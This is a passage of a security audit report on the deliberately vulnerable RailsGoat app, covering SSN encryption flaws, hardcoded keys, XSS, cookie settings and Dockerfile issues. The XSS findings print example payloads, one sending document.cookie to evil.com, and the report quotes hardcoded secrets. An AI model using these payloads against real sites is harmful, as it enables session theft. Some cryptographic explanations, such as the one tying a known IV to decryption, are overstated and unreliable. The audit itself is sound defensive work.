- **Explanation**: The `last_four` method decrypts the full SSN in memory and returns the last four digits. If this method is exposed through a controller or API endpoint (which the comment "We should probably use this" suggests is the intent), it provides a way to obtain partial SSN digits without requiring the caller to possess the encryption key. Combined with other leaked information (e.g., social engineering, data breaches), the last four digits of an SSN are a significant component for identity theft and authentication bypass.

---

### [HIGH] Unauthenticated CBC IV Oracle via `iv` Method

- **File**: `app/models/work_info.rb:34`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```ruby
  def iv
    raise "No IV for this User" unless self.key_management.try(:iv).present?
    self.key_management.iv
  end
```
- **Explanation**: The `iv` method is a public instance method that returns the initialization vector used for AES-256-CBC encryption. If this method is accessible through mass-assignment exposure, an API serializer, or any endpoint that renders model attributes, an attacker can obtain the IV. With a known IV and the ability to submit chosen plaintexts (e.g., through a separate encryption endpoint or by observing `encrypt_ssn` behavior), an attacker can perform a **padding oracle attack** or **bit-flipping attack** to decrypt the ciphertext without knowing the key.

---

### [HIGH] Unauthenticated Ciphertext Decryption via `decrypt_ssn` Method

- **File**: `app/models/work_info.rb:21`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-200
- **Evidence**:
```ruby
  def decrypt_ssn
    aes = OpenSSL::Cipher.new(cipher_type)
    aes.decrypt
    aes.key = key[0..31]
    aes.iv = iv if iv != nil
    aes.update(self.encrypted_ssn) + aes.final
  end
```
- **Explanation**: The `decrypt_ssn` method is public and returns the **full plaintext SSN**. If this method is inadvertently exposed through an API endpoint, mass-assignment vulnerability, or template rendering (e.g., `to_json` including method results), an attacker can retrieve the complete Social Security Number. The method performs no access control checks before decrypting and returning sensitive data.

---

### [MEDIUM] Unauthenticated Ciphertext Exposure via `encrypted_ssn` Attribute

- **File**: `app/models/work_info.rb:17`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```ruby
    self.encrypted_ssn = aes.update(self.SSN) + aes.final
```
- **Explanation**: The `encrypted_ssn` attribute is stored in the database and, if the model is serialized (e.g., via `as_json`, `to_json`, or a JSON API), the ciphertext will be exposed to clients. While not plaintext, exposing the ciphertext enables offline brute-force attacks if the encryption key is weak or leaked, and combined with the exposed IV (see above) enables active cryptanalysis attacks.

---

### [MEDIUM] Hardcoded Encryption Key via Constant

- **File**: `app/models/work_info.rb:30`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
  def key
    raise "Key Missing" unless KEY.present?
    KEY
  end
```
- **Explanation**: The encryption key is stored in a Ruby constant `KEY`, which is typically defined in an initializer or environment configuration. If this constant is defined in source code (rather than a secure secrets manager), it can be extracted from the repository, version control history, or memory dumps. A compromised key allows decryption of all stored SSNs. Additionally, the key is truncated to 32 bytes (`key[0..31]`), which may indicate the full key is longer and the truncation reduces effective key strength.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored Cross-Site Scripting (XSS) via `html_safe`

- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: The `current_user.first_name` value is explicitly marked as HTML-safe using `.html_safe`, which bypasses Rails' automatic HTML escaping. If an attacker can control the `first_name` field (e.g., through a registration or profile update form), they can inject arbitrary JavaScript such as `<script>document.location='https://evil.com/?c='+document.cookie</script>`. This payload will execute in the browser of every user who views the header, enabling session hijacking, credential theft, or actions performed on behalf of the victim. The developer comment on lines 41–46 acknowledges the risk but incorrectly assumes that marking content as "safe" prevents problems.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based Cross-Site Scripting (XSS) via `location.hash`

- **File**: `app/views/sessions/new.html.erb:89`
- **CWE**: CWE-79
- **Evidence**:
```javascript
    try {
      var hashParam = location.hash.split("#")[1];
      if (hashParam) {
        var paramName = hashParam.split('=')[0];
        var paramValue = decodeURIComponent(hashParam.split('=')[1]);
        // VULNERABLE: Directly writing user input to DOM
        document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
      }
    } catch(err) {
      // Silently fail
    }
```
- **Explanation**: The script reads the URL's hash fragment (`location.hash`), decodes it, and directly injects the resulting value into the DOM using `document.write` without any sanitization or encoding. An attacker can craft a malicious URL (e.g., `https://target.com/login#msg=<img src=x onerror=alert(document.cookie)>`) and trick a victim into clicking it. When the login page loads, the attacker's payload executes in the victim's browser context, enabling session hijacking, credential theft, or further phishing attacks.

## config/initializers/constants.rb

### [CRITICAL] Hardcoded Cryptographic Secrets in Source Code

- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A salt used for access token generation and an initialization vector (IV) are hardcoded directly in the source code. Anyone with access to the repository (including through a source-code leak, insider threat, or public repo) can extract these values. With the salt, an attacker can forge or brute-force access tokens. With the IV, an attacker can decrypt ciphertexts produced with this IV, completely undermining the confidentiality guarantees of the encryption scheme. These secrets should be loaded from environment variables or a secrets manager at runtime.

## config/initializers/key.rb

### [HIGH] Hardcoded Cryptographic Key

- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```ruby
KEY = "123456789101112123456789101112123456789101112"
```
- **Explanation**: The application uses a hardcoded, static string as a cryptographic key for non-production environments. Because this value is embedded directly in the source code, any attacker with access to the repository (or the ability to decompile the application) can easily extract the key. This allows the attacker to forge valid tokens, decrypt sensitive data, or bypass security controls that rely on this key, leading to a complete compromise of the application's security mechanisms.

## config/initializers/session_store.rb

### [MEDIUM] Session cookie accessible to client-side JavaScript (Missing HttpOnly flag)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is configured with `httponly: false`, which allows client-side scripts (e.g., via `document.cookie`) to read the cookie's value. If the application is vulnerable to Cross-Site Scripting (XSS), an attacker can inject a script to steal the user's session cookie, leading to session hijacking and unauthorized access to the user's account. The `httponly` flag should be set to `true` to prevent JavaScript access to the session identifier.

## openshift-configs/Dockerfile

### [MEDIUM] Outdated Base Image with Known Vulnerabilities

- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 is an outdated version with multiple known CVEs (e.g., CVE-2021-28965, CVE-2020-25613, and others in the 2.6.x branch). Additionally, the base image tag does not specify a digest or a slim/variant, pulling in a full Debian-based image with a larger attack surface. An attacker can exploit known vulnerabilities in the Ruby runtime or underlying OS packages to achieve remote code execution, information disclosure, or denial of service.

---

### [MEDIUM] Unpinned System Package Installation

- **File**: `openshift-configs/Dockerfile:2`
- **CWE**: CWE-1104
- **Evidence**:
```
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: System packages are installed without version pinning. This makes builds non-reproducible and means that at any point a compromised or vulnerable package version could be pulled in. Additionally, the apt cache is not cleaned (`rm -rf /var/lib/apt/lists/*` is missing), leaving package metadata in the image layer that can aid an attacker in fingerprinting and targeting the system.

---

### [LOW] Sensitive Files Copied into Image via Broad ADD

- **File**: `openshift-configs/Dockerfile:8`
- **CWE**: CWE-200
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: This copies the entire build context into the image without a `.dockerignore` safeguard. If the repository contains sensitive files (e.g., `.env`, credentials, private keys, CI/CD secrets, or configuration files with tokens), they will be baked into the image layers and accessible to anyone who can pull or inspect the image. An attacker with registry access can extract these secrets.
